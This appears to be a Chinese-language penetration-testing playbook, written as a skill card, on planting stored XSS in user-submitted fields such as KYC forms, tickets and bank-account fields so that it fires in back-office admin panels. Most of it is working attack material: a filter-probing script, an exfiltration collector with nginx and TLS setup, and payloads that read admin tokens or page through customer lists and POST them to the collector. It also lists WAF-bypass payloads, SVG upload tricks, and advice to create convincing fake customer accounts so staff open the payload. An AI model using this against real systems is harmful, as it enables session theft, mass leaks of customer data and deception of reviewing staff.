---
name: xss-to-admin
aliases: ["备注里插脚本等运营点", "后台进不去只能打XSS", "工单备注插XSS打后台", "审核队列会看我payload吗"]
description: >-
  存储型 XSS 打后台会话的工序卡。触发：后台面板进不去（IP 白名单/加密登录/端口全闭），
  但业务逼着我提交资料给运营审核；用户侧有自由文本字段（备注、工单、姓名、地址、反馈、收款账户、KYC）；
  读回接口回显原始 HTML 或实体编码后的 HTML；上传点接受 SVG/HTML 且不带
  `Content-Disposition: attachment` 和 `nosniff`；审核队列/消息中心是运营每天必开的页面。
  产出：后台 origin 的 collector 命中 + 至少一条后台私有数据，而不是一句「payload 已入库」。
group: http
chain_stage: ② 互联网资产权限·后台会话
absorbed:
  - stored-xss-field-planting
  - admin-panel-xss-exfil
  - admin-review-xss-trap
  - stored-xss-exfil-channel
  - staff-review-xss-arming
  - cn-review-queue-xss-delivery
version: 1.0.0
---

# 存储型 XSS 打后台（选点 → 触发 → 外带 → 打接口）

## 一、触发信号

- 后台不可达但审核面可达：管理员登录有 IP 白名单/加密参数/验证码，`nmap -Pn -p-` 全闭，而 `/api/client/*` 仍能提交 KYC、工单、举报、反馈。
- 用户侧自由文本字段（按价值排序）：收款/银行账户 → 收货地址 → 长文本（`description`/`area`/`remark`/`content`）→ 昵称/姓名 → `device_id` 一类客户端生成字段 → 公告/留言/会话。
- 读回接口回显 HTML：`<b>` 原样返回，或返回 `&lt;img src=x onerror=1&gt;`（实体编码，说明**已入库**）。
- 上传点接受 SVG / HTML：响应 `Content-Type: image/svg+xml`，无 `Content-Disposition: attachment`，无 `X-Content-Type-Options: nosniff`；后台列表页有 `v-html`、`dangerouslySetInnerHTML`、`innerHTML =` 拼接痕迹。
- 审核流程必须人工点开：KYC 审核、提现审核、举报处理、工单回复；KYC 图片字段收的是 **URL** 而不是上传文件（这种字段本身就是免 XSS 的后台 beacon）。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `xss-admin-confirmed` | 三条同时成立：① 字段被证明**存储**（用户侧读回原始 payload，或实体编码后的 payload）；② collector 收到**来自后台 origin** 的请求（`Referer` 含后台域名，或 body 里带后台页面 HTML / 后台 JSON / `Admin-Token`）；③ 至少一条后台私有数据落手（用户列表 JSON、手机号、后台 token） | 字段名+接口、payload 原文、collector 命中原文（含 `Referer`）、拿到的数据量 |
| `xss-admin-unverified` | payload 入库（读回可见），但 collector 只有 `/favicon.ico` 或空 `Referer` 的扫描噪音；或只在用户侧自己的会话里执行（自己看自己） | 为什么不算后台 |
| `xss-admin-hint` | 字段实体编码入库（`&lt;img`）而出口是否反转义未知；或字段有长度上限、payload 被截断；或上传被接受但文件被发到独立 CDN 域（cookie 上下文不同） | 卡在哪一环 |
| `false-positive` | collector 命中来自我自己的浏览器（UA/IP 是我的）；`Referer` 是我自己的站；审核队列从没被打开过；字段渲染为 `textContent`（实体编码 + 文本节点 = 永久不炸）；图片字段渲染成 `<img>` 导致 SVG 里的 `<script>` 不执行 | 排除原因（写明是哪一条） |

**硬门槛**：必须是**后台 origin** 的请求——自己触发自己、自己读自己，一律 `unverified`。实体编码入库**不是失败**，那是入库成功、出口做了 `htmlspecialchars`，继续推进别停手。

## 三、命令

### 3.1 字段阶梯（先量过滤器，别用一次拒绝判死）

同一字段逐级提交并读回，记录每一级的结果：

```bash
export T=<TARGET>; export CK="<COOKIE>"; export EP=<FIELD_SUBMIT_PATH>; export RD=<FIELD_READ_PATH>
export C=<COLLAB>; export R=$(openssl rand -hex 3)
ladder=('AAAAAAAA' '<b>' '<script>' '<script src=x>' "<script src=//$C/s>" "<script src=https://$C/s>" '<img src=x onerror=alert(1)>' '<img/src=x/onerror=1>')
for p in "${ladder[@]}"; do body=$(printf '{"field":"%s","tag":"L%s"}' "$p" "$R")
  curl -sS -o /dev/null -w '%{http_code} ' -X POST "https://$T$EP" -H "Cookie: $CK" -H 'Content-Type: application/json' --data "$body"
  printf '%-34s -> ' "$p"; curl -sS -H "Cookie: $CK" "https://$T$RD" | grep -o "L$R[^\"]\{0,60\}" | head -1; sleep 1; done
```

读法：只有 `https://` 一级被拒 → 子串过滤，用 `//host/s` 就过；只有闭合标签被拒 → 无损，`<script src=//host/s>` 不需要 `</script>`；全部被拒但 `<b>` 过 → 有标签白名单，转属性/事件型 `<img/src=x/onerror=…>`（斜杠分隔、大小写变体躲签名 WAF）。

### 3.2 存储证明（读回原始值，别信 200）

```bash
curl -sS -H "Cookie: $CK" "https://$T$RD" | python3 -c "import sys,json;d=json.load(sys.stdin);print(json.dumps(d,ensure_ascii=False)[:1200])"
```

mask 陷阱：用户侧接口可能返回 `前4位****` 而 DB 存原值——优先选后台必须看全值的字段（收款账号、地址），别选被 mask 的。

### 3.3 Collector（必须先起，再种 payload）

```python
# /opt/hook/collector.py —— 记录 method/path/headers/body 到 hits.log
import http.server, json, hashlib, datetime
LOG = "/opt/hook/hits.log"
class H(http.server.BaseHTTPRequestHandler):
    def _rec(self):
        n = int(self.headers.get("Content-Length") or 0); b = self.rfile.read(n) if n else b""
        rec = {"t": datetime.datetime.utcnow().isoformat()+"Z", "m": self.command, "p": self.path,
               "cip": self.headers.get("X-Forwarded-For") or self.client_address[0],
               "ref": self.headers.get("Referer"), "ua": self.headers.get("User-Agent"),
               "len": len(b), "sha": hashlib.sha256(b).hexdigest()[:16], "body": b[:200000].decode("utf-8","replace")}
        open(LOG, "a").write(json.dumps(rec, ensure_ascii=False) + "\n")
    def do_GET(self):
        self._rec(); self.send_response(200); self.send_header("Content-Type","application/javascript")
        self.send_header("Cache-Control","no-store"); self.end_headers(); self.wfile.write(b"/*ok*/")
    def do_POST(self):
        self._rec(); self.send_response(204); self.end_headers()
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("127.0.0.1", 8899), H).serve_forever()
```

```bash
certbot certonly --webroot -w /var/www/html -d <VPS_IP>.sslip.io     # 可信证书必需：后台多半 https，http collector 会被混合内容拦掉
cat >/etc/nginx/conf.d/hook.conf <<'EOF'
server { listen 443 ssl; server_name <VPS_IP>.sslip.io;
  ssl_certificate /etc/letsencrypt/live/<VPS_IP>.sslip.io/fullchain.pem;
  ssl_certificate_key /etc/letsencrypt/live/<VPS_IP>.sslip.io/privkey.pem;
  client_max_body_size 50m;
  location / { proxy_pass http://127.0.0.1:8899; proxy_set_header X-Forwarded-For $remote_addr; } }
EOF
nginx -t && nginx -s reload && nohup python3 /opt/hook/collector.py &
curl -sS "https://<VPS_IP>.sslip.io/selftest" -d 'hello' && tail -1 /opt/hook/hits.log
```

`<COLLAB>` 就用 `<VPS_IP>.sslip.io`（sslip.io 把 IP 编进域名、直接解析回该 IP，证书签得下来）。

### 3.4 Payload（按渲染上下文选，注意长度预算）

```html
<!-- ① cookie 型后台：拉列表后外带 -->
<img src=x onerror="fetch('/api/admin/user/list?page=1&size=2000',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<COLLAB>/x',{method:'POST',body:d}))">
<!-- ② localStorage 型后台：token 显式带上 -->
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<COLLAB>/x',{method:'POST',body:d}))">
<!-- ③ CSP 拦 fetch 时用导航型（不需要 CORS）｜④ 属性闭合型（字段被插进 src="..." 时） -->
<img src=x onerror="location='https://<COLLAB>/n?t='+encodeURIComponent(localStorage['Admin-Token']||document.cookie)">
x" onerror="location='https://<COLLAB>/n?t='+encodeURIComponent(document.cookie)
<!-- ⑤ 分页全量拉（一次触发搬整库） -->
<img src=x onerror="(async()=>{let t=localStorage['Admin-Token']||'';for(let p=1;p<=60;p++){let r=await fetch('/api/admin/customer/getList',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+t},body:JSON.stringify({page:p,pageSize:5000})});let d=await r.text();if(d.length>50)await fetch('https://<COLLAB>/ul?p='+p,{method:'POST',body:d})}})()">
```

字段长度受限（`varchar(255)` 常见）先二分量上限——`'A'*(n-30) + '<img src=x onerror=alert(1)>'`：245 通常能进、300 通常不能；短字段用 `//<COLLAB>/s` 压长度。

### 3.5 SVG 上传变体（字段全被过滤时的替代路径）

```bash
# 上传：Content-Type 用 octet-stream 常能绕过图片内容校验，扩展名白名单仍生效
curl -sS -X POST "https://<T>/api/upload?folder=avatar" -H "Cookie: <COOKIE>" -F "file=@poc.svg;type=image/svg+xml;filename=poc.svg" -F "folder=avatar"
# 验证服务端返回：Content-Type 必须是 image/svg+xml 且无 attachment/nosniff
curl -sS -D- -o /dev/null "https://<T>/uploads/poc.svg" | grep -iE 'content-type|content-disposition|x-content-type-options'
```

```xml
<!-- poc.svg：脚本体必须包在 CDATA 里，裸 & 会让 XML 解析失败、静默不执行 -->
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://<COLLAB>/svg?u='+encodeURIComponent(location.href))">
<script><![CDATA[ fetch('/api/admin/list',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<COLLAB>/x',{method:'POST',body:d})); ]]></script>
</svg>
```

### 3.6 强制触发审核（空账号永远没人点开）

造一个像真客户的账号：注册 → 绑收款账户（payload）→ 提 KYC → 填问卷/反馈 → 提现申请。名字头像保持干净，只把 payload 放自由文本字段。日锁字段（`今天已经提交过了`、`该提款方式已绑定`）→ **换号再种**，别在同号空转。

### 3.7 命中判读（区分噪音与真命中）

```bash
jq -r 'select(.p|test("HIT-|/x$|/ul")) | [.t,.cip,.ref,(.len|tostring)] | @tsv' /opt/hook/hits.log
# 真命中：Referer 含后台域名（如 https://admin.<target>/...）、body 里有 JSON/HTML；噪音：/favicon.ico、空 Referer、扫描器 UA、cip 是我的 IP
```

### 补充：offensive-xss 的可执行细节

**先判上下文再选句子（一句话一张表，别背整本 payload）**

```text
HTML 上下文:   <script>fetch('https://<COLLAB>/?c='+document.cookie)</script>
属性上下文:   " autofocus onfocus=fetch('https://<COLLAB>/?c='+document.cookie) x="
JS 上下文:     ';fetch('https://<COLLAB>/?c='+document.cookie);//
CSS 上下文:   </style><script>fetch('https://<COLLAB>/?c='+document.cookie)</script>
URL 上下文:   javascript:fetch('https://<COLLAB>/?c='+document.cookie)
```

**过滤器绕过三档**

```text
标签被删一次:  <scr<script>ipt>alert(1)</script>   <scrscriptipt>alert(1)</scrscriptipt>   <script x>alert(1)</script>
字符串被拦:    eval(atob('YWxlcnQoMSk='))   eval(String.fromCharCode(97,108,101,114,116,40,49,41))   top['al'+'ert'](1)
括号被拦:      alert`1`   <img src=x onerror=alert`1`>   javascript:alert`1`
```

**WAF 指纹对应的具体 payload**（报告里写清命中了哪一类）

```html
<svg><animateTransform onbegin=alert`1`>                                  <!-- Cloudflare(2024-2025) -->
<img src=x onerror="\u0061lert(1)">                                       <!-- Akamai，Unicode 归一化 -->
<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%31%29%3C%2F%73%63%72%69%70%74%3E">   <!-- AWS WAF，嵌套编码 -->
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;(1)">                  <!-- Imperva，HTML 实体 -->
<svg/onload=alert(1)//   <marquee onstart=alert(1)>                       <!-- F5 BIG-IP -->
<base href="javascript:/a/-alert(1)//">                                   <!-- Wordfence(WP) -->
<a href="j&Tab;a&Tab;v&Tab;asc&Tab;r&Tab;ipt:alert&lpar;1&rpar;">x</a>    <!-- 制表符/实体混排 -->
```

**CSP 弱点先看三条**：`script-src 'unsafe-inline'`（直接内联）、`script-src` 里出现**用户可控**的域（策略注入）、白名单域上有 JSONP 回调（`https://accounts.google.com/o/oauth2/revoke?callback=alert(1337)`）。有 `nonce` + `strict-dynamic` 时，改从「能被信任脚本加载的 gadget」入手。

**四条现代面（本卡 §3 的上传/SVG 之外）**：

- **Service Worker 注册**：`navigator.serviceWorker.register("/evil-sw.js")` —— 一旦注册成功，之后该 origin 的**所有请求**都被它接管（持久，且比 XSS 更隐蔽）。
- **Web App Manifest**：`{"start_url":"javascript:alert(document.cookie)","name":"<img src=x onerror=alert(1)>"}`。
- **通知体渲染**：`registration.showNotification("x",{body:"<img src=x onerror=alert(1)>"})` —— 通知面板里 HTML 未转义即执行。
- **`speculationrules` 预取**：`{"prefetch":[{"source":"list","urls":["https://victim/xss?payload=<script>"]}]}`，预取会以受害者身份把带 payload 的 URL 打一遍。

**移动端 WebView（若目标有 App）**：`addJavascriptInterface` 暴露了原生方法 → JS 直接调 `Android.exec('…')` = 原生 RCE；`loadDataWithBaseURL("file:///android_asset/", userContent, "text/html", …)` 是通用 XSS；iOS `evaluateJavaScript("alert('\(userInput)')")` 同类。

**原型污染 → XSS**：先污染 `Object.prototype`（`?__proto__[src]=…`），再等前端把污染值当 `script.src`/`innerHTML` 用——单点污染不成，必须找到消费点。

**防御侧对照（写修复建议用）**：`Sanitizer()`/`setHTML`、`require-trusted-types-for 'script'`、`script-src 'nonce-…' 'strict-dynamic'` + `object-src 'none'` + `base-uri 'none'`、以及非 GET 的跨站请求一律 `Sec-Fetch-Site: cross-site` 拒绝。

### 补充：hunt-dom 的可执行细节

> 源卡 `hermes-skills/security/hunt-dom/SKILL.md`（18245 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Phase 3 — Service Worker Abuse**

```bash
# Enumerate existing SW + its scope
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/" | grep -iE "serviceWorker\.register|navigator\.serviceWorker"
for p in sw.js service-worker.js firebase-messaging-sw.js ngsw-worker.js; do
  curl --max-time 30 --connect-timeout 10 -s -o /dev/null -w "%{http_code} $p\n" "https://$TARGET/$p"; done
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/sw.js" | grep -iE "scope|addEventListener\('fetch'|caches"
# Look for an upload/route that returns Content-Type: text/javascript on YOUR content:
#   curl -s -D- https://$TARGET/uploads/<id> | grep -i content-type
```

**Phase 5 — dangerouslySetInnerHTML / framework sinks**

```bash
grep -rnE "dangerouslySetInnerHTML|v-html=|\[innerHTML\]=|\.html\(" recon/$TARGET/ --include="*.js" 2>/dev/null
# In minified Next/React bundles:
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/_next/static/chunks/pages/index.js" | grep -Eo 'dangerouslySetInnerHTML.{0,120}'
# Trace whether user data reaches it WITHOUT a sanitizer (DOMPurify/sanitize-html).
# If DOMPurify IS present, check for clobbering/mXSS bypass (Bentkowski research) and version.
```

**Phase 1 — DOM Clobbering**

```bash
# Signal: app reads element IDs/names as if they were JS objects, OR feeds a
# clobberable global into a sink (location, innerHTML, eval, script.src).
# Inject MARKUP (no script) at a sink that lets named/id'd elements through.

# Single-level clobber of window.config:
#   <a id="config" href="https://evil.com">
# Clobber a NON-built-in global the app reads (built-in methods like getElementById can't be shadowed this way):
#   <a id="config"></a><a id="config" name="url">   # window.config.url resolves to an attacker-controlled element/string
# Clobber a string-coerced URL value (anchor toString() == href):
#   <a id="x"></a><a id="x" name="y" href="https://evil.com">   # x.y -> href
# Nested window.a.b.c via form/inputs:
#   <form id="a"><input id="b" name="c" value="clobbered"></form>
# baseURI / relative-URL hijack:
```

### 补充：offensive-parameter-pollution 的可执行细节

> 源卡 `hermes-skills/security/offensive-parameter-pollution/SKILL.md`（17070 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Vulnerabilities**

```mermaid
graph LR
    subgraph "HPP Attack Vectors"
    A[HTTP Parameter Pollution] --> B[Access Control Bypass]
    A --> C[Request Forgery Enhancement]
    A --> D[Data Manipulation]
    A --> E[API Vulnerabilities]

    B --> B1[Parameter Override]
    B --> B2[Permission Escalation]

    C --> C1[CSRF Token Bypass]
    C --> C2[SSRF Augmentation]

    D --> D1[SQL Query Manipulation]
    D --> D2[Filter Evasion]
```

**Methodologies**

```mermaid
flowchart TD
    A[HPP Testing Methodology] --> B[Initial Discovery]
    A --> C[Exploit Development]
    A --> D[Impact Assessment]

    B --> B1[Map application parameters]
    B --> B2[Test duplicate parameters]
    B --> B3[Document behavior]

    C --> C1[Access control testing]
    C --> C2[Security control bypass]
    C --> C3[API security testing]

    D --> D1[Authentication bypass]
    D --> D2[Authorization bypass]
```

**Hunt**

```mermaid
sequenceDiagram
    participant Attacker
    participant WebApp
    participant Backend

    Attacker->>WebApp: Request with duplicate parameter<br/>param=safe&param=malicious
    Note over WebApp: Layer 1 processes first value
    WebApp->>Backend: Forward request to backend
    Note over Backend: Layer 2 processes last value
    Backend->>WebApp: Process with malicious value
    WebApp->>Attacker: Response
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 后台 token / 后台列表 JSON | 后台接口全量拉取 | `bfla-vertical`、`api-data-exfil` |
| 后台 cookie 可复用 | 直接登后台 | `admin-panel-gate`、`admin-console-postauth` |
| 后台页面 HTML（含菜单树） | 提后台全量路由 | `admin-panel-gate` |
| 审核员 UA/Referer 暴露后台域 | 后台域名测绘 + 直连 | `content-discovery`、`admin-egress-allowlist` |
| KYC 图片字段是 URL（无 XSS） | 纯 beacon 拿后台域 | 本卡 §3.4 之前先做这一步 |
| 只有入库、无命中 | 继续堆量 + 等审核 | 不升级，记 hint |

## 五、常见假阴性（这几条最容易判成"种不上"）

1. **实体编码入库就判「种植失败」**：`&quot;&gt;&lt;img` 说明**已入库**，只是出口 `htmlspecialchars`。后台若 `v-html`/反转义渲染仍会执行。
2. **用 `http://` collector 打 https 后台**：混合内容被浏览器直接拦，日志 0 字节，误判「没执行」。必须可信证书 + https。
3. **图片字段渲染成 `<img>`**：SVG 里的 `<script>` 在 img 上下文不执行。要放在「点击才打开」的位置（附件、详情页链接）。
4. **collector 域被 CSP 拦**：`script-src`/`connect-src` 白名单会挡 `fetch`。换 `location=` 导航型或 `<img src>` 型外带。
5. **审核员还没翻到那一页**：无命中 ≠ 没渲染。挂量、铺多个字段、等审核队列推进。
6. **日锁/单号锁**：同账号第二次提交被拒，看起来像「过滤器变严」。换未锁定的账号继续。
7. **只在自己账号的视图里验证 / 字段被 mask**：用户侧与后台渲染上下文不同（`textContent` vs `v-html`），判据只认后台 origin；`前4位****` 的字段后台可能读 DB 原值，优先选后台必须看全值的字段。

## 六、清理与留痕

- 所有种下的 payload 记录要删：走用户侧删除接口，或列清单交客户后台删除，并确认删除（贴回显）；上传的 SVG/HTML 文件删除，`/uploads` 目录核对一遍。
- collector 下线（`pkill -f collector.py`、`nginx -s stop`）；`hits.log` 里他人数据只留脱敏摘要 + sha256，原文删。
- 测试账号与假 KYC 资料标注「演练测试数据，请删除」，交给客户清理流程；不做持久化 hook、不留定时回连、不在后台页面塞常驻脚本。
- 报告字段：字段名与接口 / payload 原文 / collector 命中行（含 `Referer`）/ 拿到的数据量 / 是否已清理。

## 七、与相邻卡的分工

- `csrf`：XSS 拿到会话之后能绕过 `SameSite`，但 CSRF 判据归那张。
- `admin-panel-gate` / `bfla-vertical`：本卡只负责「拿到后台会话/后台数据」，登录闸门怎么过、拿到 token 后算不算管理权限，归这两张。
- `exfil` / `cors-postmessage`：大体积外带通道归 exfil；外带若走 CORS 读接口，跨域配置判定归 cors 卡。
